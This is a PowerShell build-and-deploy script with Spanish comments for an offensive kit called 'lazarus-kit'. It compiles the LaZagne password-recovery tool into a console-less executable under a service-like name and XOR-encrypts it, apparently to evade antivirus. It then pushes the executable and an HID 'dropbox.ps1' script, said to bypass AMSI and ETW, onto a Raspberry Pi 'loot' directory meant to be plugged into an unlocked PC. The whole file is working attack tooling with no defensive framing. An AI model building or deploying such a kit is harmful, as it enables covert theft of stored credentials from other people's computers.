# ============================================================
# lazarus-kit: setup.ps1
# Compila, cifra y despliega todo en la Pi de un tiron.
# Ejecutar desde la raiz del repo en un PC Windows con Python.
# ============================================================

param(
    [string]$PiHost     = "172.16.0.1",
    [string]$PiUser     = "lazarus",
    [string]$PiLootDir  = "/home/lazarus/loot",
    [int]$UploadPort    = 8080,
    [int]$FilePort      = 8081,
    [switch]$SkipCompile,
    [switch]$SkipUpload
)

$ErrorActionPreference = "Stop"
$repoRoot = $PSScriptRoot
$xorKey = [byte[]]@(0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53) # MSBCOPTS

Write-Host "`n=== lazarus-kit setup ===" -ForegroundColor Cyan
Write-Host "Pi: $PiUser@$PiHost"
Write-Host "Loot dir: $PiLootDir"
Write-Host ""

# --- 1. Quitar debug logging de mozilla.py ---
Write-Host "[1/6] Limpiando debug logging de mozilla.py..." -ForegroundColor Yellow
$mozFile = Join-Path $repoRoot "lazagne\lazagne\softwares\browsers\mozilla.py"
if (Test-Path $mozFile) {
    $content = Get-Content $mozFile -Raw
    if ($content -match '_dbg_log') {
        # Quitar el metodo _dbg_log y todas las llamadas self._dbg_log(...)
        $content = $content -replace '(?m)^    def _dbg_log\(self, msg\):.*?(?=\n    def )', ''
        $content = $content -replace '(?m)^\s+self\._dbg_log\([^)]+\)\s*\n', ''
        Set-Content $mozFile $content -Encoding utf8 -NoNewline
        Write-Host "  Debug logging eliminado" -ForegroundColor Green
    } else {
        Write-Host "  No habia debug logging, OK" -ForegroundColor Green
    }
}

# --- 2. Compilar con PyInstaller ---
if (-not $SkipCompile) {
    Write-Host "`n[2/6] Compilando LaZagne con PyInstaller..." -ForegroundColor Yellow

    $venvDir = Join-Path $repoRoot "lazagne\venv"
    if (-not (Test-Path $venvDir)) {
        Write-Host "  Creando venv..."
        python -m venv $venvDir
    }

    $activate = Join-Path $venvDir "Scripts\Activate.ps1"
    & $activate

    # Instalar dependencias si faltan
    pip install pyinstaller pyasn1 2>$null | Out-Null

    $specFile = Join-Path $repoRoot "build\svcdata.spec"

    # Poner --noconsole en el spec
    $specContent = Get-Content $specFile -Raw
    if ($specContent -match 'console=True') {
        $specContent = $specContent -replace 'console=True', 'console=False'
        Set-Content $specFile $specContent -Encoding utf8 -NoNewline
        Write-Host "  Spec actualizado a --noconsole" -ForegroundColor Green
    }

    $buildDir = Join-Path $repoRoot "build"
    Push-Location $buildDir
    pyinstaller --clean --noconfirm svcdata.spec
    Pop-Location

    $exePath = Join-Path $repoRoot "build\dist\svcdata.exe"
    if (-not (Test-Path $exePath)) {
        Write-Host "  ERROR: svcdata.exe no se genero!" -ForegroundColor Red
        exit 1
    }
    $exeSize = [math]::Round((Get-Item $exePath).Length / 1MB, 1)
    Write-Host "  svcdata.exe compilado: $exeSize MB" -ForegroundColor Green
} else {
    Write-Host "`n[2/6] Compilacion saltada (SkipCompile)" -ForegroundColor DarkGray
    $exePath = Join-Path $repoRoot "build\dist\svcdata.exe"
}

# --- 3. Cifrar XOR ---
Write-Host "`n[3/6] Cifrando XOR (key: MSBCOPTS)..." -ForegroundColor Yellow
$binPath = Join-Path $repoRoot "build\svcdata.bin"

if (Test-Path $exePath) {
    $raw = [System.IO.File]::ReadAllBytes($exePath)
    $enc = [byte[]]::new($raw.Length)
    for ($i = 0; $i -lt $raw.Length; $i++) {
        $enc[$i] = $raw[$i] -bxor $xorKey[$i % $xorKey.Length]
    }
    [System.IO.File]::WriteAllBytes($binPath, $enc)
    $binSize = [math]::Round((Get-Item $binPath).Length / 1MB, 1)
    Write-Host "  svcdata.bin cifrado: $binSize MB" -ForegroundColor Green
} else {
    Write-Host "  ERROR: no existe $exePath" -ForegroundColor Red
    exit 1
}

# --- 4. Preparar dropbox.ps1 con rutas actualizadas ---
Write-Host "`n[4/6] Preparando dropbox.ps1..." -ForegroundColor Yellow
$dropboxSrc = Join-Path $repoRoot "deploy\dropbox.ps1"
$dropboxContent = Get-Content $dropboxSrc -Raw

# Actualizar rutas si hacen referencia a /home/doro/
if ($dropboxContent -match '/home/doro/') {
    $dropboxDeploy = $dropboxContent -replace '/home/doro/loot', $PiLootDir
    $dropboxDeploy = $dropboxDeploy -replace '/home/doro/', "/home/$PiUser/"
    $dropboxDeployPath = Join-Path $repoRoot "build\dropbox_deploy.ps1"
    Set-Content $dropboxDeployPath $dropboxDeploy -Encoding utf8 -NoNewline
    Write-Host "  Rutas actualizadas a $PiLootDir" -ForegroundColor Green
} else {
    $dropboxDeployPath = $dropboxSrc
    Write-Host "  Sin rutas /home/doro/, usando tal cual" -ForegroundColor Green
}

if ($SkipUpload) {
    Write-Host "`n[5/6] Upload saltado (SkipUpload)" -ForegroundColor DarkGray
    Write-Host "[6/6] Verificacion saltada" -ForegroundColor DarkGray
    Write-Host "`n=== Build completado en build\ ===" -ForegroundColor Cyan
    Write-Host "  svcdata.bin: $binPath"
    Write-Host "  dropbox.ps1: $dropboxDeployPath"
    exit 0
}

# --- 5. Subir a la Pi ---
Write-Host "`n[5/6] Subiendo a la Pi ($PiHost)..." -ForegroundColor Yellow

$uploadUrl = "http://${PiHost}:${UploadPort}/upload"

try {
    # Subir svcdata.bin
    Write-Host "  Subiendo svcdata.bin ($binSize MB)..."
    Invoke-RestMethod -Uri $uploadUrl -Method Post -InFile $binPath `
        -ContentType "application/octet-stream" `
        -Headers @{"X-Filename"="svcdata.bin"} -TimeoutSec 120
    Write-Host "  svcdata.bin subido" -ForegroundColor Green

    # Subir dropbox.ps1
    Write-Host "  Subiendo dropbox.ps1..."
    Invoke-RestMethod -Uri $uploadUrl -Method Post -InFile $dropboxDeployPath `
        -ContentType "application/octet-stream" `
        -Headers @{"X-Filename"="dropbox.ps1"} -TimeoutSec 30
    Write-Host "  dropbox.ps1 subido" -ForegroundColor Green
} catch {
    Write-Host "  ERROR subiendo: $_" -ForegroundColor Red
    Write-Host "  Asegurate de que la Pi esta conectada por USB y el upload server corre en $uploadUrl" -ForegroundColor Red
    exit 1
}

# --- 6. Mover ficheros en la Pi ---
Write-Host "`n[6/6] Organizando ficheros en la Pi..." -ForegroundColor Yellow

$sshCmd = "mkdir -p $PiLootDir && " +
          "cp /tmp/uploads/svcdata.bin $PiLootDir/svcdata.bin && " +
          "cp /tmp/uploads/dropbox.ps1 $PiLootDir/dropbox.ps1 && " +
          "echo 'svcdata.bin:' && wc -c $PiLootDir/svcdata.bin && " +
          "echo 'dropbox.ps1:' && wc -c $PiLootDir/dropbox.ps1"

try {
    ssh -o ConnectTimeout=5 "${PiUser}@${PiHost}" $sshCmd
    Write-Host "  Ficheros en $PiLootDir" -ForegroundColor Green
} catch {
    Write-Host "  SSH fallo (key auth puede estar roto). Los ficheros estan en /tmp/uploads/ de la Pi." -ForegroundColor Yellow
    Write-Host "  Muevelos manualmente:" -ForegroundColor Yellow
    Write-Host "    ssh ${PiUser}@${PiHost}"
    Write-Host "    mkdir -p $PiLootDir"
    Write-Host "    cp /tmp/uploads/svcdata.bin $PiLootDir/"
    Write-Host "    cp /tmp/uploads/dropbox.ps1 $PiLootDir/"
}

Write-Host "`n=== lazarus-kit desplegado ===" -ForegroundColor Cyan
Write-Host "Pi: ${PiUser}@${PiHost}:${PiLootDir}"
Write-Host "  svcdata.bin  (LaZagne exe cifrado XOR)"
Write-Host "  dropbox.ps1  (script HID con AMSI + ETW + Ghost)"
Write-Host ""
Write-Host "Para probar: enchufa la Pi a un PC con sesion desbloqueada." -ForegroundColor Green
